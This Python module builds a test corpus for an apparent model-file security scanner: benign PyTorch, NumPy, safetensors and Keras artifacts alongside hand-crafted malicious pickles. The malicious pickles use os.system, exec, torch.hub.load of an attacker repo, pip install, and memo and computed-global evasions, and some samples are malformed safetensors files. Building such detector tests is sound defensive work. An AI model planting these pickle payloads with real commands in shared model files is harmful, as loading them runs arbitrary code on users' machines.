"""Build the evaluation corpus: legitimate model artifacts plus attack artifacts.

SAFETY: every malicious artifact here is produced as raw bytes. Nothing in this
module ever calls pickle.load / torch.load / numpy.load(allow_pickle=True), and
payload commands are inert strings (echo). Do not load these files.

Pickles that reference libraries we don't want as dependencies (torch, pip,
sklearn) are hand-assembled from opcodes, exactly as an attacker would.
"""
from __future__ import annotations

import io
import json
import os
import pickle
import struct
import zipfile
from dataclasses import dataclass
from pathlib import Path

PROTO2 = b"\x80\x02"


def g(module: str, name: str) -> bytes:
    """GLOBAL opcode: import module.name"""
    return b"c" + module.encode() + b"\n" + name.encode() + b"\n"


def s(text: str) -> bytes:
    """SHORT_BINUNICODE / BINUNICODE string push."""
    raw = text.encode()
    return (b"\x8c" + bytes([len(raw)]) if len(raw) < 256 else b"X" + struct.pack("<I", len(raw))) + raw


def call1(module: str, name: str, arg: str) -> bytes:
    """module.name(arg) via GLOBAL + TUPLE1 + REDUCE, protocol 2."""
    return PROTO2 + g(module, name) + s(arg) + b"\x85" + b"R" + b"."


class _Reduce:
    """Object whose pickle calls fn(*args) on load. Creating the bytes is harmless."""
    def __init__(self, fn, args):
        self.fn, self.args = fn, args

    def __reduce__(self):
        return self.fn, self.args


def torch_like_state_dict() -> bytes:
    """Protocol-2 pickle shaped like torch.save(model.state_dict()): an OrderedDict of tensors
    rebuilt via torch._utils._rebuild_tensor_v2 with persistent storage ids."""
    storage = (b"(" + s("storage") + g("torch", "FloatStorage") + s("0") + s("cpu") + b"K\x04" + b"t" + b"Q")
    tensor = (g("torch._utils", "_rebuild_tensor_v2") + b"(" + storage + b"K\x00" + b"K\x04\x85"
              + b"K\x01\x85" + b"\x89" + g("collections", "OrderedDict") + b")R" + b"t" + b"R")
    return PROTO2 + g("collections", "OrderedDict") + b")R" + b"(" + s("linear.weight") + tensor + b"u" + b"."


def torch_zip(pkl: bytes, weights: bool = True) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("archive/data.pkl", pkl)
        zf.writestr("archive/version", "3\n")
        if weights:
            zf.writestr("archive/data/0", struct.pack("<4f", 0.1, 0.2, 0.3, 0.4))
    return buf.getvalue()


def safetensors(tensors: dict[str, tuple[str, list[int], bytes]], meta: dict | None = None,
                corrupt: str | None = None) -> bytes:
    header, data, off = {}, b"", 0
    for name, (dtype, shape, raw) in tensors.items():
        header[name] = {"dtype": dtype, "shape": shape, "data_offsets": [off, off + len(raw)]}
        data += raw
        off += len(raw)
    if meta:
        header["__metadata__"] = meta
    if corrupt == "out_of_bounds":
        first = next(iter(tensors))
        header[first]["data_offsets"] = [0, len(data) + 4096]
    h = json.dumps(header).encode()
    hlen = len(h) if corrupt != "huge_header" else (1 << 40)
    return struct.pack("<Q", hlen) + h + data


def npy(arr_bytes_header: dict, payload: bytes) -> bytes:
    hdr = repr(arr_bytes_header).encode()
    hdr += b" " * (63 - (len(hdr) + 10) % 64) + b"\n"
    return b"\x93NUMPY\x01\x00" + struct.pack("<H", len(hdr)) + hdr + payload


def keras_zip(with_lambda: bool) -> bytes:
    layers = [{"class_name": "Dense", "config": {"name": "dense", "units": 4}}]
    if with_lambda:
        layers.append({"class_name": "Lambda", "config": {"name": "preprocess",
                       "function": {"class_name": "__lambda__", "config": {"code": "4wEAAAAAAAAA"}}}})
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("config.json", json.dumps({"class_name": "Sequential", "config": {"layers": layers}}))
        zf.writestr("metadata.json", json.dumps({"keras_version": "3.6.0"}))
    return buf.getvalue()


@dataclass
class Sample:
    name: str
    filename: str
    malicious: bool
    technique: str
    data: bytes


def build() -> list[Sample]:
    import numpy as np  # only used to produce genuine NumPy pickles/arrays; never to load anything

    benign_np = io.BytesIO(); np.save(benign_np, np.arange(6, dtype=np.float32)); benign_np = benign_np.getvalue()
    w = struct.pack("<4f", 1, 2, 3, 4)
    harmless = "echo modelguard-defanged-test"

    memo_trick = (b"\x80\x04" + s("builtins") + b"\x94" + s("exec") + b"\x94"
                  + b"h\x00" + b"h\x01" + b"\x93" + s("print(1)") + b"\x85R.")
    computed = (PROTO2 + g("_codecs", "encode") + s("os") + s("latin1") + b"\x86R"
                + s("system") + b"\x93" + s("echo x") + b"\x85R.")

    return [
        # ---------- legitimate artifacts ----------
        Sample("B1", "pytorch_model.bin", False, "PyTorch zip checkpoint (state_dict)", torch_zip(torch_like_state_dict())),
        Sample("B2", "legacy.pt", False, "legacy raw-pickle PyTorch state_dict", torch_like_state_dict()),
        Sample("B3", "array.pkl", False, "NumPy array pickled with protocol 5 (STACK_GLOBAL)",
               pickle.dumps(np.arange(4.0), protocol=5)),
        Sample("B4", "config.pkl", False, "plain dict of hyperparameters",
               pickle.dumps({"lr": 3e-4, "layers": [64, 64], "name": "mlp"}, protocol=4)),
        Sample("B5", "model.safetensors", False, "valid safetensors",
               safetensors({"w": ("F32", [2, 2], w)}, meta={"format": "pt"})),
        Sample("B6", "weights.npy", False, "NumPy float array", benign_np),
        Sample("B7", "model.joblib", False, "scikit-learn estimator (copyreg + sklearn classes)",
               PROTO2 + g("copyreg", "_reconstructor") + b"(" + g("sklearn.linear_model._base", "LinearRegression")
               + g("builtins", "object") + b"Ntq\x00R}" + s("fit_intercept") + b"\x88sb."),
        Sample("B8", "model.keras", False, "Keras v3 model without Lambda layers", keras_zip(False)),
        # ---------- attacks ----------
        Sample("M1", "evil_os.pkl", True, "os.system via __reduce__", pickle.dumps(_Reduce(os.system, (harmless,)))),
        Sample("M2", "evil_exec.pkl", True, "builtins.exec of a code string", call1("builtins", "exec", "print('x')")),
        Sample("M3", "evil_subprocess.pkl", True, "subprocess.getoutput", call1("subprocess", "getoutput", harmless)),
        Sample("M4", "evil_timeit.pkl", True, "timeit.timeit executes its stmt argument (denylist bypass)",
               call1("timeit", "timeit", "__import__('os').system('echo x')")),
        Sample("M5", "evil_pdb.pkl", True, "pdb.run executes a statement (denylist bypass)", call1("pdb", "run", "print(1)")),
        Sample("M6", "evil_hub.pkl", True, "torch.hub.load pulls and runs remote code (denylist bypass)",
               call1("torch.hub", "load", "attacker/repo.invalid")),
        Sample("M7", "evil_pip.pkl", True, "pip.main installs an attacker package (denylist bypass)",
               call1("pip", "main", "install")),
        Sample("M8", "evil_marshal.pkl", True, "marshal.loads of bytecode (denylist bypass)", call1("marshal", "loads", "c")),
        Sample("M9", "evil_forkexec.pkl", True, "_posixsubprocess.fork_exec: callable on no list at all",
               call1("_posixsubprocess", "fork_exec", "x")),
        Sample("M10", "evil_memo.pkl", True, "STACK_GLOBAL resolved through the memo (string-matching evasion)", memo_trick),
        Sample("M11", "evil_computed.pkl", True, "STACK_GLOBAL whose module name is computed at load time", computed),
        Sample("M12", "evil_trailing.pt", True, "benign pickle followed by a second malicious pickle",
               pickle.dumps({"a": 1}) + call1("os", "system", harmless)),
        Sample("M13", "pytorch_model_evil.bin", True, "PyTorch zip whose data.pkl runs os.system",
               torch_zip(call1("os", "system", harmless))),
        Sample("M14", "evil_object.npy", True, "NumPy object array carrying a malicious pickle",
               npy({"descr": "|O", "fortran_order": False, "shape": (1,)}, call1("os", "system", harmless))),
        Sample("M15", "evil_oob.safetensors", True, "safetensors tensor pointing outside the file",
               safetensors({"w": ("F32", [2, 2], w)}, corrupt="out_of_bounds")),
        Sample("M16", "evil_header.safetensors", True, "safetensors header length of 1 TiB (allocation attack)",
               safetensors({"w": ("F32", [2, 2], w)}, corrupt="huge_header")),
        Sample("M17", "evil_lambda.keras", True, "Keras Lambda layer with serialized bytecode", keras_zip(True)),
        Sample("M18", "evil_truncated.pkl", True, "truncated / malformed pickle stream", call1("os", "system", harmless)[:-6]),
    ]


def write(out_dir: str | Path) -> list[Sample]:
    out = Path(out_dir)
    out.mkdir(parents=True, exist_ok=True)
    samples = build()
    for smp in samples:
        (out / f"{smp.name}_{smp.filename}").write_bytes(smp.data)
    return samples
